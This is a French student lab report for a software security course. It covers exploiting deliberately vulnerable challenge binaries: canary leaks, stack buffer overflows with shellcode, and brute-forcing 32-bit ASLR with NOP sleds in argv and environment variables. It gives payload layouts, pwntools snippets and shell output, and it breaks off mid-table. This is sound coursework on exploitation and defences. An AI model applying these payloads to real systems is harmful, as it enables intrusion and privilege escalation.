---
title: "HEIG-VD - SLB"
subtitle: "Rapport Labo 2 « exploits »"
author:
  - "Groupe : B1"
  - "Khelfi Amine"
  - "Ledda Anthony"
  - "Mikhail Shashkov"
date: "20.12.2026"
highlight-style: pygments
output: pdf_document
geometry: margin=1.5cm
toc: yes
header-includes:
  - \usepackage[margins=raggedright]{floatrow}
  - \usepackage{pagecolor}
  - \usepackage{xcolor}
  - \usepackage{framed}
  - \usepackage{fvextra}
  - \definecolor{codefg}{HTML}{e8e8e8}
  - \definecolor{codebg}{HTML}{1e1e1e}
  - \definecolor{linenum}{HTML}{858585}
  - \definecolor{diffadd}{HTML}{4ec94e}
  - \definecolor{diffdel}{HTML}{ff6b6b}
  - \definecolor{diffhunk}{HTML}{6cb6ff}
  - \definecolor{bashcyan}{HTML}{56b6c2}
  - \definecolor{bashgold}{HTML}{e5c07b}

  - \renewenvironment{Shaded}{\begin{snugshade}}{\end{snugshade}}
  - \definecolor{shadecolor}{HTML}{1e1e1e}
  - \renewcommand{\theFancyVerbLine}{\textcolor{linenum}{\scriptsize\arabic{FancyVerbLine}}}
  - \renewcommand{\FancyVerbFormatLine}[1]{\color{codefg}#1}
  - \DefineVerbatimEnvironment{Highlighting}{Verbatim}{numbers=left,numbersep=8pt,xleftmargin=18pt,breaklines,breakanywhere,breaknonspaceingroup,commandchars=\\\{\},formatcom=\color{codefg}}

  - \renewcommand{\VariableTok}[1]{\textcolor{diffadd}{#1}}
  - \renewcommand{\StringTok}[1]{\textcolor{diffdel}{#1}}
  - \renewcommand{\DataTypeTok}[1]{\textcolor{diffhunk}{#1}}
  - \renewcommand{\KeywordTok}[1]{\textcolor{bashcyan}{#1}}
  - \renewcommand{\BuiltInTok}[1]{\textcolor{bashgold}{#1}}
  - \renewcommand{\ExtensionTok}[1]{\textcolor{codefg}{#1}}
  - \renewcommand{\ControlFlowTok}[1]{\textcolor{bashcyan}{#1}} 
  - \renewcommand{\FunctionTok}[1]{\textcolor{bashcyan}{#1}}
---

\newpage

# Partie 3 - Défenses

## 3.1 chall3 (64 bits, ASLR actif)

### Manipulation 3.1.1 - Analyse Ghidra

La comparaison de `chall2.64` et de `chall3` dans Ghidra donne les fonctions
utilisateur suivantes :

| Fonction | `chall2.64` | `chall3` |
| ---------------------------------- | ---------------------------------: | ------------------------------: |
| `normalise` | `0x4011d6` | `0x401256` |
| `win` | `0x401237` | `0x4012b7` |
| `format` | `0x4013f3` | `0x401512` |
| `askChoice` | absente | `0x40172b` |
| `main` | `0x401581` | `0x4017ec` |

### Question 3.1.1 - Nouvelles fonctions

La seule nouvelle fonction utilisateur est **`askChoice`** (`0x40172b`). Elle
affiche le menu `encrypt` / `config` / `stop`, lit un entier avec `scanf("%d")`
et recommence tant qu'il n'est pas compris entre 1 et 3.

`main` est aussi modifiée : elle appelle `askChoice` dans une boucle. Le choix 1
appelle `format(buffer)`, le choix 2 relit la clé XOR avec `scanf("%s", buffer)`
et le choix 3 quitte. Ces nouvelles fonctionnalités permettent donc d'enchaîner
une fuite et une écriture **dans le même processus**.

![Décompilation de askChoice dans Ghidra](img/3_1_ghidra_askChoice.png)

### Question 3.1.2 - Protections

| Protection | État | Preuve |
| ------------- | --------- | ------------------------------------------------------------------------------ |
| Canary | actif | Lecture de `fs:0x28`, sauvegarde en `[rbp-0x8]`, puis vérification et appel à `__stack_chk_fail@plt` dans `format`. |
| NX | inactif | `GNU_STACK` est en `RWE` ; `NX disabled` avec `checksec.sh` ; `Stack: Executable` et `RWX` avec `pwn checksec`. |
| PIE | inactif | `No PIE` : adresses fixes. |
| RELRO | partiel | `Partial RELRO`, pas de `BIND_NOW`. |
| ASLR | actif | `randomize_va_space = 2`. |
| FORTIFY | inactif | Aucun import `_chk` ; `fgets` et `strlen` sont appelés directement. |

Quelques sorties obtenues sur la VM :

```text
$ bash ./checksec.sh --file chall3
Partial RELRO   Canary found      NX disabled   No PIE          No RPATH   No RUNPATH   chall3
$ readelf -lW chall3 | grep GNU_STACK
  GNU_STACK      0x000000 0x0000000000000000 0x0000000000000000 0x00000 0x000000 RWE 0x10
$ cat /proc/sys/kernel/randomize_va_space
2
```

Effets sur le code généré de `format` :

- **Prologue** : ajout de `MOV RAX,qword ptr FS:[0x28]` puis sauvegarde en
  `[RBP + local_10]` (`[rbp-0x8]`).
- **Épilogue** : rechargement du canary, comparaison avec `fs:0x28`, puis appel
  à `__stack_chk_fail` si les valeurs diffèrent.
- **Réorganisation** : le buffer passe de `[rbp-0x100]` dans `chall2.64` à
  `[rbp-0xd0]` dans `chall3`. Les variables scalaires sont déplacées sous le
  buffer et le canary est placé juste avant le contexte sauvegardé.

![Prologue de format dans Ghidra](img/3_1_ghidra_canary_prologue.png)

![Épilogue de format dans Ghidra](img/3_1_ghidra_canary_epilogue.png)

### Question 3.1.3 - Stratégie contre l'ASLR et les protections

- **Fuite du canary** : `encrypt` appelle `format(buffer)` avec une position et
  une longueur non contrôlées. Dans le frame de `format`, le buffer est en
  `[rbp-0xd0]` et le canary en `[rbp-0x8]`, soit à l'offset
  `0xd0 - 0x8 = 0xc8 = 200`. Avec la position `200` et la longueur `16`, on lit
  le canary puis le saved RBP de `format`, qui est celui de `main`.
- **Adresse du buffer** : lors de l'exécution sur la VM,
  `canary = 0x2d1225fbc4631900` et `main_rbp = 0x00007ffc92524cc0`. Le buffer
  de `main` étant en `[rbp-0x70]` :
  `buf = 0x00007ffc92524cc0 - 0x70 = 0x00007ffc92524c50`.
- **Écriture** : dans `main`, le choix `config` exécute `scanf("%s", buffer)`
  sans borne. Le buffer est à 104 octets du canary, 112 octets du saved RBP et
  120 octets du saved RIP. On y place le shellcode, on restaure le canary et on
  remplace le saved RIP par `buf`. La pile étant exécutable, le `ret` exécute
  le shellcode.
- **Outil : pwntools**, car il faut garder le processus vivant, automatiser les
  échanges avec les prompts, convertir la fuite avec `unhex` et `u64`, puis
  envoyer des adresses 64 bits avec `p64`. Le script utilise un PTY, car les
  prompts de `chall3` ne sont pas flushés sur un simple pipe.

### Manipulation 3.1.2 - Shell avec bash_shellcode64.c

Le script [exploit_chall3.py](defenses/exploit_chall3.py) réalise la fuite,
calcule `buf` et envoie le payload. Avec `randomize_va_space = 2`, il obtient un
shell ; `id` confirme l'exécution du shellcode.

![Shell obtenu sur la VM avec l'ASLR active](img/3_1_shell.png)

### Question 3.1.4 - Payloads

**Payload 1 - fuite**

| Entrée | Taille | Rôle |
| -------------------- | ---------: | ---------------------------------------------------------------------- |
| `argv[1] = b"A"` | 1 | Clé XOR non vide de longueur 1. |
| `b"1\n"` | 2 | Choisir `encrypt`. |
| `b"AAAA\n"` | 5 | Chaîne valide pour `fgets`. |
| `b"200\n"` | 4 | Position du canary dans le frame de `format`. |
| `b"16\n"` | 3 | Lire le canary (8 octets) et le saved RBP (8 octets). |

**Payload 2 - exploitation**

Payload de 128 octets envoyé à `config` et lu par `scanf("%s", buffer)` :

| Octets | Taille | Rôle |
| -------------------------------------- | --------: | ----------------------------------------------------- |
| `b"\x90" * 81` | 81 | NOP sled jusqu'au canary (`81 + 23 = 104`). |
| Shellcode de `bash_shellcode64.c` | 23 | Exécute `execve("/bin//sh", NULL, NULL)`. |
| `p64(canary)` | 8 | Restaure le canary fuité. |
| `b"B" * 8` | 8 | Faux saved RBP. |
| `p64(buf)` | 8 | Écrase le saved RIP par l'adresse du buffer. |

**Déclenchement**

Le choix `stop` (`b"3\n"`, 2 octets) fait sortir `main` de sa boucle. Le canary
est valide, puis `leave; ret` saute dans le NOP sled et exécute le shellcode.

### Question 3.1.5 - Script

Fichier : [exploit_chall3.py](defenses/exploit_chall3.py), reproduit en [Annexe A](#annexe-a).

| Lignes | Rôle |
| ------------- | --------------------------------------------------------------------------------------- |
| 9–20 | Binaire, logging, shellcode fourni et constantes. |
| 23–25 | Lancement avec la clé `"A"` dans un PTY. |
| 28–37 | Envoi de `encrypt` et décodage de la fuite. |
| 40–50 | Calcul du canary, de `main_rbp` et de `buf`. |
| 52–57 | Construction du payload de 128 octets. |
| 59–63 | Relance si un octet blanc couperait `scanf`. |
| 65–68 | Envoi par `config`, puis `stop` pour déclencher le `ret`. |
| 70–85 | Essais suivants ; mode `CHECK` ou shell interactif. |

\newpage

## 3.2 chall4 (32 bits, brute force ASLR)

Environnement : VM Ubuntu 26.04 du cours (`slb@jeb-ubuntu-2026`), ASLR système actif.

```bash
cat /proc/sys/kernel/randomize_va_space
2
```

Shellcode utilisé : `bash_shellcode32.c` fourni (28 octets). Scripts ([Annexe B](#annexe-b)) : `common.py`
(paramètres et fonctions communes), `check_offset.py`, `exploit_noaslr.py`,
`median_chall4.py`, `brute.py`.

### Manipulation 3.2.1 - Analyse et exploit sans ASLR

**Protections.**

```bash
checksec --file=chall4
RELRO           STACK CANARY      NX            PIE
Partial RELRO   No canary found   NX disabled   No PIE

readelf -lW chall4 | grep -i stack
  GNU_STACK      0x000000 0x00000000 0x00000000 0x00000 0x00000 RWE 0x10
```

Pas de canary, pas de PIE, et le segment `GNU_STACK` a les droits **RWE** : la pile est
exécutable (binaire compilé avec `-z execstack`). Un shellcode placé sur la pile peut donc
être exécuté. Seule l'ASLR protège ce binaire.

**Analyse.** Le programme ne contient que deux fonctions utilisateur : `main` appelle
`bufferSample(argv[1])`.

```text
0x080491d7 <+30>:  push   eax                       ; argv[1]
0x080491d8 <+31>:  call   0x8049186 <bufferSample>

Dump of assembler code for function bufferSample:
0x08049186 <+0>:   push   ebp
0x08049187 <+1>:   mov    ebp,esp
0x08049189 <+3>:   sub    esp,0x408
0x08049192 <+12>:  push   DWORD PTR [ebp+0x8]       ; src = argv[1]
0x08049195 <+15>:  lea    eax,[ebp-0x408]           ; dest = buffer
0x0804919b <+21>:  push   eax
0x0804919c <+22>:  call   0x8049050 <strcpy@plt>
0x080491a7 <+33>:  lea    eax,[ebp-0x408]
0x080491ad <+39>:  push   eax
0x080491ae <+40>:  call   0x8049060 <puts@plt>
0x080491b7 <+49>:  leave
0x080491b8 <+50>:  ret
```

`bufferSample` copie l'argument dans un buffer situé en `[ebp-0x408]` avec `strcpy`, sans
contrôle de taille, puis l'affiche avec `puts`.

Stack frame de `bufferSample` :

| Adresse | Contenu | Taille |
| ------------------ | --------------------------------------------------------------------- | ------------- |
| `ebp+0x8` | arg1 : pointeur vers `argv[1]` | 4 |
| `ebp+0x4` | saved EIP (`0x080491dd`, retour dans `main`) | 4 |
| `ebp` | saved EBP | 4 |
| `ebp-0x408` | buffer | 1032 |

La distance entre le début du buffer et saved EIP est donc de 0x408 + 4 = **1036 octets**.
Vérification dynamique avec `check_offset.py` (motif `cyclic(1100)` en argument, lecture
d'EIP dans le core dump) :

```text
[*] Process '.../chall4' stopped with exit code -11 (SIGSEGV)
    EIP:       0x6b61616a
0x6b61616a 1036
```

**Exploit sans ASLR.** `exploit_noaslr.py` lit d'abord l'adresse du buffer sous GDB avec
l'ASLR désactivé, puis lance `chall4` avec `setarch -R` (ASLR désactivé) et le payload
décrit en Q3.2.2. L'adresse de retour vise le milieu du NOP sled :

```bash
python3 exploit_noaslr.py
buffer @ 0xffffd5b0  ->  ret = 0xffffd798
[+] Starting local process '/usr/bin/setarch'
[*] Switching to interactive mode
\x90\x90\x90 ... 1\xc0Ph//shh/bin ... BBBBBBBB\x98\xd7\xff\xff
ls
__pycache__  chall3  chall5           common.py    exploit_noaslr.py
bof          chall4  check_offset.py  core.101199  pwntools_example_bof.py
```

On obtient un shell `/bin/sh` (la commande `ls` est exécutée par le shell lancé par le
shellcode).

Pour que l'adresse lue sous GDB soit exactement celle de l'exécution réelle, GDB est lancé
avec le même chemin absolu, sans passer par un shell (`set startup-with-shell off`), et sans
les variables `LINES`/`COLUMNS` qu'il ajoute normalement. Sinon, la pile serait décalée de
quelques dizaines d'octets entre GDB et l'exécution normale.

### Question 3.2.1 - Différence chall4 / buffer2

- **Taille du buffer** : `chall4` réserve 0x408 = 1032 octets pour son buffer, alors que
  `smallbuf` de `buffer2` est un petit buffer, trop petit pour contenir un shellcode
  précédé d'un NOP sled. Dans `chall4`, le shellcode (28 octets) et un long NOP sled
  tiennent entièrement **dans** le buffer.
- **Pas d'affichage des adresses** : la version de `buffer2` vue en cours affichait
  l'adresse de `smallbuf` (`DEBUG1: smallbuf @0x...`). `chall4` n'affiche que le contenu
  du buffer (`puts`), il faut donc retrouver l'adresse du buffer avec GDB.
- Le reste est identique : `strcpy(buffer, argv[1])` sans contrôle, pas de canary,
  pile exécutable, pas de PIE.

### Question 3.2.2 - Modification du payload

Avec `buffer2`, la place disponible dans `smallbuf` ne permettait pas d'y mettre un sled
utile avant le shellcode. Pour `chall4`, tout le payload tient dans le buffer : on
augmente le padding à 1036 octets, on place le NOP sled et le shellcode au début du
buffer, et l'adresse de retour pointe au milieu du sled.

Payload (1040 octets, passé en `argv[1]`) :

| # | Octets | Taille | Rôle |
| ---- | --------------------- | -------- | ------------------------------------------------------------------ |
| 1 | `\x90` × 976 | 976 | NOP sled : atterrir n'importe où dedans mène au shellcode |
| 2 | `bash_shellcode32.c` | 28 | `execve("/bin//sh", NULL, NULL)` puis `exit` |
| 3 | `B` × 32 | 32 | espace de sécurité : le shellcode fait des `push` qui écrivent sous ESP (vers saved EIP) ; sans cet espace, ils écraseraient la fin du shellcode |
| 4 | `\x98\xd7\xff\xff` | 4 | écrase saved EIP avec `0xffffd798` (milieu du sled, little endian) |

Aucun octet `\x00` dans le payload (vérifié par le script) : `strcpy` s'arrêterait au
premier zéro.

### Manipulation 3.2.2 - Adresse médiane

Le script `median_chall4.py` lance `chall4` 1000 fois sous GDB **avec l'ASLR actif**
(`set disable-randomization off`), avec un argument de même longueur que le payload final
(1040 octets), s'arrête sur l'appel à `strcpy` et relève l'adresse du buffer (`$ebp-0x408`).

```bash
python3 median_chall4.py argv 1000
[argv] n=1000 min=0xff7fcce0 max=0xffffac90 median=0xffc01730
spread = 7.99 MiB, distinct = 1000
0xff7fcce0 ############ 63
0xff87cadc ############# 67
0xff8fc8d8 ############# 65
0xff97c6d4 ########### 57
0xff9fc4d0 ############ 62
0xffa7c2cc ############## 71
0xffafc0c8 ########### 58
0xffb7bec4 ########### 56
0xffbfbcc0 ############## 72
0xffc7babc ############# 66
0xffcfb8b8 ############ 60
0xffd7b6b4 ############# 66
0xffdfb4b0 ############## 70
0xffe7b2ac ######### 48
0xffefb0a8 ############# 66
0xfff7aea4 ########## 53
```

### Question 3.2.3 - Valeur médiane

| N échantillons | Min | Max | Étendue | Médiane |
| -------------------------- | ------------------- | ------------------- | ---------------- | ------------------- |
| 1000 | `0xff7fcce0` | `0xffffac90` | 7,99 MiB | `0xffc01730` |

La médiane trouvée est **`0xffc01730`**.

Justification : les 1000 adresses sont toutes différentes et réparties sur environ
8 MiB (2^23 octets). Elles sont toujours alignées sur 16 octets (elles finissent toutes par
0), ce qui donne 2^23 / 2^4 = 2^19 ≈ 524 000 positions possibles pour le buffer. Cela
correspond à l'estimation du cours pour Ubuntu récent (environ 500 000 positions).

L'histogramme est plat (entre 48 et 72 valeurs par tranche) : la position de la pile est
tirée de manière **uniforme** dans cette plage. La médiane tombe donc au milieu de la plage
(le centre (min+max)/2 vaut `0xffbfd3b8`, à 16 Ko de la médiane). Avec une répartition
uniforme, la médiane n'est pas plus probable qu'une autre adresse de la plage. Son
intérêt est qu'elle se trouve loin des bords et qu'elle n'est pas influencée par une valeur
extrême. C'est donc une bonne cible fixe pour le brute force.

### Question 3.2.4 - Script

Fichiers : `common.py` (fonction `probe`) et `median_chall4.py` ([Annexe B](#annexe-b)).

`common.py` :

| Lignes | Rôle |
| -------- | -------------------------------------------------------------------------------------------- |
| 3 | chemin absolu du binaire, identique sous GDB et lors des vraies exécutions (même argv[0], donc même position de pile) |
| 4–5 | offset buffer → saved EIP (1036) et adresse du `call strcpy` |
| 6–9 | lecture du shellcode depuis `bash_shellcode32.c` (le fichier le contient deux fois, on garde une seule copie de 28 octets) |
| 21–27 | commande GDB : sans shell (`startup-with-shell off`), **ASLR actif** (`disable-randomization off`), sans `LINES`/`COLUMNS`, breakpoint sur `strcpy`, affichage de `$ebp-0x408` (adresse du buffer) et de `environ[0]` |
| 28 | lancement de GDB avec l'environnement voulu (vide pour argv) |
| 29–30 | extraction des deux adresses dans la sortie de GDB |

`median_chall4.py` :

| Lignes | Rôle |
| -------- | -------------------------------------------------------------------------------------------- |
| 3–4 | mode (argv ou env) et nombre d'échantillons |
| 5 | environnement : vide en mode argv, variable `EGG` en mode env |
| 6 | argument de 1040 octets, même longueur que le payload (la longueur de argv décale la pile) |
| 8 | N exécutions sous GDB, adresses triées |
| 9 | calcul de la médiane |
| 10–11 | affichage min, max, médiane, étendue, nombre de valeurs distinctes |
| 12–15 | histogramme en 16 tranches |
| 16 | sauvegarde des échantillons dans `samples_argv.txt` |

### Manipulation 3.2.3 - Brute force avec payload dans argv

Le script `brute.py` (mode `argv`) relance `chall4` en boucle, **avec l'ASLR actif**, en
passant toujours le même payload (celui de Q3.2.2). L'adresse de retour est fixe : la
médiane trouvée en 3.2.2 plus la moitié du sled, `0xffc01730 + 976/2 = 0xffc01918`.
À chaque essai, le script envoie `echo PWNED; id` sur l'entrée standard : si le shellcode a
été exécuté, le shell lancé répond `PWNED`. Sinon, le programme plante (SIGSEGV) et on
recommence.

```bash
cat /proc/sys/kernel/randomize_va_space
2
python3 brute.py argv 0xffc01730
[argv] target ret = 0xffc01918
[argv] 500 tries, 58 s
[argv] 1000 tries, 117 s
...
[argv] 3000 tries, 348 s
[argv] SHELL after 3086 tries, 358.3 s
uid=1002(slb) gid=1002(slb) groups=1002(slb),4(adm),24(cdrom),27(sudo),...
```

### Question 3.2.5 - Résultat

- Succès : **oui**, shell obtenu avec l'ASLR actif.
- Nombre d'essais : **3086**.
- Durée : **358 s (≈ 6 minutes)**, soit environ 8,6 essais par seconde.

C'est cohérent avec la théorie : le buffer peut se trouver à 2^19 ≈ 524 000 positions
(3.2.3) et le sled en couvre 976 / 16 = 61. La probabilité de réussite par essai est donc
d'environ 61 / 524 288 ≈ 1 / 8600, soit 8600 essais en moyenne. Nous avons eu un peu de
chance : la probabilité de réussir en 3086 essais ou moins vaut
1 − (1 − 1/8600)^3086 ≈ 30 %. Une nouvelle tentative pourrait prendre plusieurs fois plus
de temps.

### Question 3.2.6 - Optimisation du payload

Optimisations :

- **NOP sled le plus long possible** : le sled occupe 976 des 1040 octets du payload. Il ne
  reste que le shellcode (28 octets), l'espace de sécurité de 32 octets pour les `push` du
  shellcode et l'adresse de retour. Il suffit que l'adresse de retour tombe n'importe où
  dans le sled, au lieu de tomber exactement sur le début du shellcode.
- **Adresse de retour au milieu du sled** et calculée à partir de la médiane : la cible est
  au centre de la plage possible, loin des bords.
- **Mesure de l'adresse dans les mêmes conditions que l'attaque** : même chemin absolu, même
  longueur d'argument, même environnement (vide) sous GDB et lors du brute force. Ainsi le
  décalage entre la mesure et l'exécution réelle est nul.

Réduction de l'espace à bruteforcer :

- Sans sled, il faudrait tomber sur l'adresse exacte du shellcode : 1 position sur
  524 288, soit ~524 000 essais en moyenne (≈ 17 heures à 8,6 essais/s).
- Avec le sled de 976 octets : 61 positions sur 524 288, soit ~8600 essais en moyenne.
- Réduction théorique : **×61**. Empiriquement, nos 3086 essais représentent une
  réduction d'environ ×170 par rapport à 524 288 (avec la part de chance discutée en
  3.2.5). L'ordre de grandeur de la réduction est donc de **10^2**.

### Manipulation 3.2.4 - Payload dans une variable d'environnement

Astuce du tutoriel : les variables d'environnement sont copiées en haut de la pile du
processus, dans la même zone que celle qui est randomisée, et une seule variable peut
contenir jusqu'à 128 Ko. On y place un NOP sled beaucoup plus long que le buffer :
`EGG = \x90 × 130000 + shellcode`. L'argument ne sert plus qu'à écraser saved EIP :
`"A" × 1036 + adresse de retour`.

L'adresse de la variable est mesurée comme en 3.2.2, sous GDB avec l'ASLR actif et
l'environnement `{EGG}` : au breakpoint sur `strcpy`, `*(char **)environ` donne l'adresse
de la chaîne `"EGG=..."` (même principe que `x/100s *((char **)environ)`).

```bash
python3 median_chall4.py env 300
[env] n=300 min=0xff7e73e4 max=0xfffd83e4 median=0xffbbdbe4
spread = 7.94 MiB, distinct = 288
cut -c8- samples_env.txt | sort | uniq -c
    300 3e4
```

Observation : les 300 adresses de `EGG` se terminent toutes par `3e4`. La variable
d'environnement ne bouge donc que par pages entières de 4 Ko : 8 MiB / 4 Ko = 2^11 = 2048
positions possibles, d'où les doublons (288 valeurs distinctes sur 300). Le buffer, plus
bas dans la pile, a lui 2^19 positions (alignement 16 octets) : il subit en plus un décalage
aléatoire à l'intérieur de la page (2^11 × 2^8 = 2^19).

Remarque : la médiane `0xffbbdbe4` ne se termine pas par `3e4` car, avec un nombre pair
d'échantillons, la médiane est la moyenne des deux valeurs centrales.

Le brute force vise le milieu du sled : `0xffbbdbe4 + 4 ("EGG=") + 130028/2 = 0xffbcd9de`.

```bash
python3 brute.py env 0xffbbdbe4
[env] target ret = 0xffbcd9de
[env] SHELL after 88 tries, 10.5 s
uid=1002(slb) gid=1002(slb) groups=1002(slb),4(adm),24(cdrom),27(sudo),...
```

### Question 3.2.7 - Résultat

- Succès : **oui**, shell obtenu avec l'ASLR actif.
- Nombre d'essais : **88**.
- Durée : **10,5 s**.

Théoriquement, le sled couvre 130 000 octets sur une plage de 8 MiB, soit une probabilité
d'environ 1/65 par essai (≈ 65 essais en moyenne). 88 essais est cohérent (on a environ
74 % de chances de réussir en 88 essais ou moins).

### Question 3.2.8 - Optimisation et réduction

Optimisation : le payload est séparé en deux. Le NOP sled et le shellcode ne sont plus
limités par la taille du buffer (1036 octets) mais par la taille maximale d'une variable
d'environnement (128 Ko). On utilise un sled de 130 000 octets, 133 fois plus long que
celui de 3.2.3. L'argument ne contient plus que le padding et l'adresse de retour.

| Méthode | Taille du sled | Probabilité par essai | Essais attendus | Essais mesurés | Durée |
| ---------- | ------------------ | -------------------------- | ------------------- | ------------------ | --------- |
| argv | 976 o | ≈ 1/8600 | ≈ 8600 | 3086 | 358 s |
| env | 130 000 o | ≈ 1/65 | ≈ 65 | 88 | 10,5 s |

Réduction de l'espace à bruteforcer : théoriquement ×133 (rapport des tailles de sled),
empiriquement ×35 sur nos mesures (3086 / 88, avec une part de chance dans les deux cas).
L'ordre de grandeur de la réduction est **10^2**. En temps, on passe de plusieurs minutes
à quelques secondes.

On pourrait encore aller plus loin avec plusieurs variables (EGG1, EGG2, ...) jusqu'à la
limite totale d'environ 2 Mo pour les arguments et l'environnement : le sled couvrirait
alors environ un quart de la plage, et l'attaque réussirait en quelques essais.

### Question 3.2.9 - Conclusion sur l'ASLR 32 bits

Nos mesures montrent que l'ASLR en 32 bits n'offre qu'une entropie faible : environ 2^19
positions pour le buffer et seulement 2^11 pour les variables d'environnement, sur une
plage de 8 MiB. Elle est insuffisante dans les cas suivants :

- **L'attaquant peut relancer le programme autant de fois qu'il veut** : programme local
  comme ici, ou service qui redémarre automatiquement après un crash. Chaque essai raté
  ne coûte qu'un crash. Si `chall4` était setuid root, un utilisateur local obtiendrait un
  shell root en une dizaine de secondes.
- **L'attaquant contrôle une grande zone mémoire à une position prévisible** : variables
  d'environnement, arguments, heap spray. Un long NOP sled divise directement le nombre
  d'essais nécessaires (×133 dans notre cas).
- **L'ASLR est la seule protection** : ici il n'y a ni canary, ni NX (pile exécutable). Avec
  NX, le shellcode sur la pile ne pourrait pas s'exécuter et il faudrait passer par du
  ret2libc / ROP. Avec un canary, l'écrasement de saved EIP serait détecté.

En 64 bits, la pile est randomisée sur une plage environ 2000 fois plus grande (de l'ordre
de 16 Go au lieu de 8 Mo). La même attaque demanderait de l'ordre de 10^5 essais au lieu
de 65, et les adresses contiennent des octets `\x00`, ce qui complique leur passage par
`argv` et `strcpy`. On contourne alors plutôt l'ASLR par une fuite d'adresse (comme dans
chall3) que par brute force

\newpage

## 3.3 chall5 (32 bits)

Fichier `flag` créé : `Ceci est le flag`

### Manipulation 3.3.1 - checksec

![checksec chall5](img/3_3_1.png)

### Question 3.3.1 - Protections actives

Le canary est actif.

### Question 3.3.2 - Stack frame de `secure_login`

| Adresse | Contenu | Taille | Remarque |
| :----------------------- | :------------ | :------- | :----------------------------------------------------- |
| `ebp+0x8` | - | - | aucun argument (`secure_login(void)`) |
| `ebp+0x4` (`0xffffd30c`) | saved EIP | 4 | `0x08048a76` - retour dans `main` |
| `ebp` (`0xffffd308`) | saved EBP | 4 | EBP de `main` |
| `ebp-0x4` (`0xffffd304`) | saved EDI | 4 | poussé par `push edi` (pas EBX) |
| `ebp-0x8` (`0xffffd300`) | padding | 4 | inutilisé |
| `ebp-0xc` (`0xffffd2fc`) | canary | 4 | `gs:0x14`, vérifié avant `ret` |
| `ebp-0x10` (`0xffffd2f8`) | `local_14` | 4 | `0xdeadbeef` est `myCanary` (`0x804b050`) |
| `ebp-0x204` (`0xffffd104`) | `buff2[500]` | 500 | username, 1re saisie (`secure_read`) |
| `ebp-0x3fc` (`0xffffcf0c`) | `buff1[504]` | 504 | password, 2e saisie ; passée à `check_authentication` |
| `ebp-0x408` (`0xffffcf00`) | padding bas | 12 | `esp` après prologue |

### Question 3.3.3 - Cible, effet, vulnérabilité

- On écrase : saved EIP de `secure_login`, situé à ebp+0x4.
- Effet : au `ret` de `secure_login`, on ne revient pas dans `main` mais on saute dans `win`, qui affiche « ADMIN ACCESS GRANTED ! » puis
  le contenu du fichier `flag`.
- Vulnérabilité : un buffer overflow via `secure_copy`, qui recopie la saisie jusqu'au `'\n'` sans limite de taille dans `buff1` (504B) / `buff2` (500B).

\newpage

### Manipulation 3.3.2 - Stack smashing naïf

![*** stack smashing detected ***](img/3_3_2.png){height=250px}

### Question 3.3.4 - Payload

```python
win = exe.symbols["win"]
payload = b"A" * 1024 + p32(win)
io.sendlineafter(b"Alice : ", payload)
```

| # | Octets | Taille | Rôle |
| :- | :------- | :--- | :------------------------------- |
| 1 | `A` | 1024 | Charge d'écrasement |
| 2 | `p32(win)` | 4 | Charge malveillante pour remplacer `saved EIP` |
| 3 | `\n` | 1 | Pour stopper la copie dans `secure_copy` |

Objectif : L'objectif est d'écraser `saved EIP` par l'adresse de la fonction `win` afin de contourner `secure_login`.

### Question 3.3.5 - Autre valeur nécessaire, vulnérabilité

- Valeur : Le canary
- Vulnérabilité(s) : Le programme le fuite lui-même via `printf("Password for user %s : ", username)`. C'est la faille de fuite d'information (over-read) : `secure_copy` ne termine pas `username` par `\0`, donc `%s` continue de lire la pile.
- Le payload de fuite fait 505 octets = 500 (username) + 4 (local_14) + 1 (écrase l'octet nul bas du canary).
- Reconstruction : `canary = u32(b"\x00" + 3_octets_fuités)`.

\newpage

### Manipulation 3.3.3 - Fuite puis réutilisation sur une 2e exécution

**Fuite :**

```bash
python3 -c 'import sys; sys.stdout.buffer.write(b"A"*505 + b"\n")' | ./chall5 > output.bin
xxd output.bin | tail
```

![Exécution 1 : fuite du canary](img/3_3_3_1.png){height=250px}

En mémoire, le canary est donc 00 83 0b 40 (l'octet bas réel est toujours 0x00), soit en little-endian : `0x400b8300`

**Tentative :**

Script pour création du payload.

```python
from pwn import *
exe = context.binary = ELF('./chall5')

win = exe.symbols["win"]
canary = 0x400b8300

# depuis username : canary à l'offset 504, saved EIP à 520
payload  = b"A" * 504
payload += p32(canary)
payload += b"B" * 12
payload += p32(win)       # win
open("tentative.in","wb").write(payload + b"\n")
```

Exécution avec pwndbg et utilisation de `tentative.in` en entrée.

![Exécution 2 : tentative](img/3_3_3_2.png){height=250px}

\newpage

### Question 3.3.6 - Payloads

**Payload fuite (exécution 1) :**

| # | Octets | Taille | Rôle |
| :- | :---------- | :---- | :---------------------------------- |
| 1 | `b'A' * 505` | 505 | remplit `username` (500) + `local_14` (4) + écrase l'octet bas du canary (1) pour que `%s` fuit les 3 octets suivants |

**Payload exploitation (exécution 2) :**

| # | Octets | Taille | Rôle |
| :- | :---------- | :---- | :---------------------------------- |
| 1 | `b'A' * 1008` | 1008 | remplit `password` (504) + `username` (500) + `local_14` (4) ; amène juste avant le canary (`ebp-0xc`) |
| 2 | `p32(canary)` | 4 | réinjecte le canary fuité (offset 1008 depuis `username`) ; ex. `p32(0x400b8300)` |
| 3 | `b'B' * 12` | 12 | padding 4 (`ebp-0x8`) + saved EDI 4 (`ebp-0x4`) + saved EBP 4 (`ebp`) |
| 4 | `p32(win)` | 4 | écrase le saved EIP (`ebp+0x4`, offset 1024) avec l'adresse de la fonction `win` |

### Question 3.3.7 - `win` exécutée ? Pourquoi ?

Non la manipulation précédente n'a pas fonctionné car le canary est régénéré à chaque exécution (comme on peut voir dans la Manipulation 3.3.3).

### Manipulation 3.3.4 - Exploitation dans un seul processus

![Écrasement du canary même process](img/3_3_4.png){height=250px}

\newpage

### Question 3.3.8 - Modifications des payloads

**Payload 1 :**

- Modification: Regrouper la fuite et l'exploitation dans le même processus (ne plus relancer le binaire entre les deux)
- Objectif: Utiliser le canary du processus courant, car il est régénéré à chaque execve
- Effet sur l'exploit: Le contrôle `[ebp-0xc] == gs:0x14` passe

**Payload 2 :**

- Modification: Après le `username` de fuite de 505 'A', envoyer le payload d'exploitation en mot de passe avec le canary fuité inséré à l'offset 1008
- Objectif: Le `username` a déjà servi à la fuite et écrasé l'octet bas du canary ; l'overflow depuis `password` réécrit le canary complet (offset 1008) puis le saved EIP (offset 1024)
- Effet sur l'exploit: Le ret de `secure_login` est censé sauter dans `win`

### Question 3.3.9 - Script(s)

Fichier : `exploit_chall5_intermediaire.py`

Le script réalise la fuite et l'exploitation **dans le même processus** : le canary n'est
donc pas régénéré entre les deux étapes, contrairement à l'exploitation en deux exécutions.

| Lignes | Rôle |
| ------------- | ---------------------------------------------------------------------------------------- |
